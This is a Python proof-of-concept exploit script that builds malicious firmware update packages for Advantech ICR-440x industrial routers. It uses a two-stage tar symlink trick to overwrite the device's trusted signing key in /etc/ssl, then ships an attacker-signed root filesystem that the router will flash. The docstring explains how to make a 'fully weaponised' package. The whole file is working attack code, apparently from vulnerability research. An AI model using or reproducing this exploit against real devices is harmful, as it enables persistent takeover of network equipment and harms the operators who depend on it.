#!/usr/bin/env python3
"""Build attacker-signed update packages for Advantech ICR-440x (firmware 6.5.4, B05-02).

Update chain in the vendor binary /usr/bin/abox ("fwupdate -i <pkg>"):
  1) tar -xzf <pkg> -C /tmp/                                  (root, BEFORE any check)
  2) openssl dgst -sha512 -verify /etc/ssl/pubkey.pem \\
        -signature /tmp/rootfs.sig /tmp/rootfs >/dev/null 2>&1  (exit 0 => flash /tmp/rootfs)

usage: build_evil_pkg.py <out.bin> <attacker_privkey.pem> <mode> [payload_file]
  stageA   : package 1 - ONLY a symlink member 'x' -> ../etc/ssl.  It is planted in /tmp and survives
             the 'rm -f /tmp/rootfs*' failure cleanup of the first (failing) update attempt.
  stageB   : package 2 - regular member 'x/pubkey.pem' (attacker RSA public key; BusyBox tar writes it
             through the planted symlink, i.e. onto /etc/ssl/pubkey.pem) + 'rootfs' + 'rootfs.sig'.
  symlink  : single-stage variant ('x' symlink + 'x/pubkey.pem' in ONE archive).  Does NOT work with
             BusyBox 1.36.0 (it pre-creates 'x' as a directory) - kept as a negative control.
  control  : attacker-signed payload only, trust anchor untouched - negative control.

The default 'rootfs' payload is a 64 KiB marker blob; pass a real ext4 image as [payload_file] for a
fully weaponised package (abox only checks the RSA signature before writing it to the flash partition).
"""
import os
import subprocess
import sys
import tarfile
import tempfile


def run(cmd):
    subprocess.run(cmd, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def add_file(t, name, path):
    ti = tarfile.TarInfo(name)
    ti.size = os.path.getsize(path)
    ti.mode = 0o644
    with open(path, "rb") as f:
        t.addfile(ti, f)


def main():
    if len(sys.argv) < 4:
        sys.exit(__doc__)
    out, key, mode = sys.argv[1], sys.argv[2], sys.argv[3]
    tmp = tempfile.mkdtemp(prefix="b0502_")
    pub = os.path.join(tmp, "pub.pem")
    sig = os.path.join(tmp, "rootfs.sig")
    payload = os.path.join(tmp, "rootfs")
    if len(sys.argv) > 4:
        data = open(sys.argv[4], "rb").read()
    else:
        data = (b"B05-02 PoC payload - signed with the ATTACKER key, not the Advantech key\n"
                + b"\xaa" * 65536)[:65536]
    with open(payload, "wb") as f:
        f.write(data)
    run(["openssl", "rsa", "-in", key, "-pubout", "-out", pub])               # attacker public key
    run(["openssl", "dgst", "-sha512", "-sign", key, "-out", sig, payload])  # attacker signature

    with tarfile.open(out, "w:gz", format=tarfile.GNU_FORMAT) as t:
        if mode == "stageA":
            ti = tarfile.TarInfo("x")
            ti.type = tarfile.SYMTYPE
            ti.linkname = "../etc/ssl"          # /tmp/x -> /etc/ssl
            ti.mode = 0o777
            t.addfile(ti)
        elif mode in ("stageB", "symlink"):
            if mode == "symlink":
                ti = tarfile.TarInfo("x")
                ti.type = tarfile.SYMTYPE
                ti.linkname = "../etc/ssl"
                ti.mode = 0o777
                t.addfile(ti)
            add_file(t, "x/pubkey.pem", pub)
            for name in ("rootfs", "rootfs.sig"):
                add_file(t, name, os.path.join(tmp, name))
        elif mode == "control":
            for name in ("rootfs", "rootfs.sig"):
                add_file(t, name, os.path.join(tmp, name))
        else:
            sys.exit("unknown mode " + mode)

    for f in os.listdir(tmp):
        os.unlink(os.path.join(tmp, f))
    os.rmdir(tmp)
    print("wrote %s (%d bytes, mode=%s)" % (out, os.path.getsize(out), mode))


if __name__ == "__main__":
    main()
